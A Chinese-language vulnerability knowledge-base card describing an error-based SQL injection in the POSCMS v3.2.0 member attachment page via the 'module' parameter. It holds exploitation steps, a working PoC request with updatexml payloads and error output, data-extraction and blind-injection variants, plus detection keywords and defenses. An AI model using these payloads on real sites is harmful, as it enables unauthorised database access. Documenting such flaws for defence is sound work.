---
id: web-generic-sqli-poscms-member-attachment-module-like-updatexml-error
title: POSCMS 会员附件管理 module 参数拼进 LIKE 双引号串：module=photo" or updatexml(1,concat(1,0x7e,user()),1);# 报错注入
type: scenario
domain: web
path: web/generic/sqli
technique: poscms-attachment-module-like-string-concat-updatexml-error-sqli
tags:
- sqli
- error-based
- updatexml
- php
- poscms
- codeigniter
- like-injection
- cms
- member
affected_versions: POSCMS v3.2.0（2018.11.27）
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:33:01+08:00'
  notes: '已对照原文与截图 19–22 核对：Account::attachment 取 module → Attachment_model::limit 的 related LIKE 双引号拼接、member_uid=3 cookie、module=photo%22%20or%20updatexml(...)%23 报错 Error 1105 / XPATH syntax error: ~tester@localhost 均一致；已将 PoC 响应片段中的 LIKE "dr_photo" 订正为截图中的 "dr_1_photo"；原文博客的 photo"+and+1=1 报 1064 与 Error 1690 截图来源描述一致；affected_versions 按原文标题/软件版本 POSCMS v3.2.0（2018.11.27）保留；dedup 判 new；未复跑。'
url: /docs/web/generic/sqli/web-generic-sqli-poscms-member-attachment-module-like-updatexml-error/
draft: false
kb_aliases:
- POSCMS SQL注入
- module 参数注入
- Attachment_model limit SQLi
- updatexml 报错注入
- related LIKE 注入
- 前台会员 SQL 注射
---

## 一句话结论

POSCMS 会员中心附件管理（`/index.php?s=member&c=account&m=attachment`）的 `module` GET 参数被 `Account::attachment()` 原样传给 `attachment_model->limit(..., $table)`，并在 `` $sql .= ' AND `b`.`related` LIKE "'.$this->db->dbprefix($this->siteid.'_'.$table).'-%"' `` 里直接拼进 SQL 的双引号 LIKE 字符串；提交 `module=photo" or updatexml(1,concat(1,0x7e,user()),1);#`（`#` 用 `%23`）闭合引号并注释掉尾部，即变成 updatexml 报错注入，从 “XPATH syntax error: '~tester@localhost'” 这类数据库报错回显里取 `user()` 等数据。

## 原理

- **调用链**：`diy/module/member/controllers/Account.php::attachment()` 里 `$ext = dr_safe_replace($this->input->get('ext'));`（`ext` 被过消毒）但 `$table = $this->input->get('module');` 原样流向 `$this->load->model('attachment_model'); ... list($total, $data) = $this->attachment_model->limit($this->uid, $page, $this->pagesize, $ext, $table);`。
- **拼接点**：`diy/dayrui/models/Attachment_model.php::limit($uid, $page, $pagesize, $ext, $table)`：`$table && $sql .= ' AND `b`.`related` LIKE "'.$this->db->dbprefix($this->siteid.'_'.$table).'-%"'`；`$table` 未转义，双引号上下文注入（先 `"` 闭合 LIKE 字符串再 `or …`）；语句后面还有 `ORDER BY … LIMIT …`，用 `#` 注释掉残余的 `-%"` 等。
- **报错回显**：页面上直接显示 CI 数据库错误（`Error Number: 1105`、`XPATH syntax error`、`Filename: /var/www/html/POSCMS/dayrui/models/Attachment_model.php Line Number: 40`），说明 `db_debug`/错误显示开启，可用 updatexml/extractvalue/exp 报错注入直接带出数据。
- **注入前缀**：`$this->db->dbprefix($this->siteid.'_'.$table)` 把 `siteid`（如 1）与你输入的 `module` 拼在一起再加 `-%"`；原文 payload 里 `module=photo` 后直接把 `"` 闭合，表前缀由服务端补的 `dr_1_photo` 不构成障碍——闭合后整个 WHERE 的 `AND `b`.`related` LIKE "…"` 变为可注入布尔表达式。
- **原文定位**：从别人博客的错误截图（Error 1690 `exp(~(select … from dual))` 报错注入、`SELECT count(*) as total FROM e_attachment AS a, e_attachment_1 AS b WHERE … AND b.relate…`、`models/Attachment_model.php Line Number: 40`）反推到 `module` 参数；该博客 payload 复现失败（如 `module=photo"+and+1=1` 报 1064 near "%"），改用 updatexml 成功。

## 触发条件

- POSCMS v3.2.0，能登录一个前台会员（原文 `member uid=3` 的 cookie；`s=member&c=account&m=attachment`）。
- 可访问 `/index.php?s=member&c=account&m=attachment&module=photo&ext=`（用户中心 → 基本管理 → 附件管理，随便选个分类搜索会发出该请求）。
- 数据库错误回显开启（CI `db_debug` 或页面能看到 `Error Number` / SQL）。
- `module` 未做白名单/转义；MySQL 支持 updatexml（5.1+，常见 5.5）。
- 数据库账号有读权限（默认）。

## 利用步骤

1. 登录会员，进入用户中心 → 基本管理 → 附件管理，选择某个分类（如“图片”）搜索。
2. 抓包得到：`GET /index.php?s=member&c=account&m=attachment&module=photo&ext= HTTP/1.1`。
3. 在 `module` 后注入 updatexml 报错 payload（`#` 需 `%23`，空格 URL 编码）：
   `module=photo%22%20or%20updatexml(1,concat(1,0x7e,user()),1);%23`
   → 响应出现 `Error Number: 1105` / `XPATH syntax error: '~tester@localhost'`。
4. 依次换 `database()`、`@@version`、`(select group_concat(table_name) from information_schema.tables where table_schema=database())` 等取数据；或换 `extractvalue(1,concat(0x7e,(…),0x7e))`、`exp(~(select …))`（原文引用的博客截图形式）等同类报错函数。
5. `and 1=1`/`and 1=2` 之类布尔对比可辅助确认闭合方式（原文示例 `module=photo"+and+1=1` 得到 1064 near "%" 的报错，说明拼接点在 LIKE "…" 处）。

## PoC

```http
GET /index.php?s=member&c=account&m=attachment&module=photo%22%20or%20updatexml(1,concat(1,0x7e,user()),1);%23&ext= HTTP/1.1
Host: target
Cookie: <会员登录 cookie>
```

响应片段：

```
Error Number: 1105
XPATH syntax error: '~tester@localhost'
SELECT count(*) as total FROM `dr_attachment` AS `a`, `dr_attachment_3` AS `b`
WHERE (`a`.`id`=`b`.`id` AND `a`.`siteid`=1 AND `a`.`uid`=3)
  AND `b`.`related` LIKE "dr_1_photo" or updatexml(1,concat(1,0x7e,user()),1);#-%"
Filename: /var/www/html/POSCMS/dayrui/models/Attachment_model.php
Line Number: 40
```

注：PoC 按原文 Burp 请求整理（`tester@localhost` 为原文环境 `user()`，表前缀 `dr_` / siteid / uid 依目标配置）；未在本机复跑。

## 变体与关联

- 变体：报错函数 `updatexml`/`extractvalue`/`exp(~(select …))`/`floor(rand()*2)`；Boolean 盲注 `and substr(…,1,1)=…`、时间盲注 `and sleep(2)`；闭合后 `and 1=1`/`and 1=2` 判定；`ext` 参数经 `dr_safe_replace` 处理，注入点主要在 `module`。
- 关联（隐藏参数/发现到注入的通用卡）：[[web-generic-sqli-arjun-hidden-param-intruder-diff-time-blind]]、[[web-generic-sqli-php-undefined-index-ver-param-discovery]]。
- 边界：`db_debug` 关闭/错误不回显 → 只能 Boolean/时间盲注或走别的函数；有 WAF 拦 `updatexml`/`extractvalue`/空格/引号；`module` 被加白名单或参数化；非会员不可访问；MySQL < 5.1 无 updatexml。

## 检测与防御

- 检测：请求 `module` 含 `"`、`'`、`updatexml`、`extractvalue`、`exp(`、`#`/`--`、`sleep(`；附件管理页出现数据库错误页（Error 1105/1064/1690）；`ORDER BY`/`LIMIT` 被注释的异常 SQL 日志。
- 防御：`module` 用白名单（只允许已知模块键数组）或 `$this->db->escape()` 转义；用 CI Query Builder 绑定参数而不是拼 `LIKE "…"` 字符串；`db_debug` 关闭、错误仅入日志不回显；数据库账号最小权限、只读；升级 POSCMS；WAF 拦截常见报错函数与注释符。
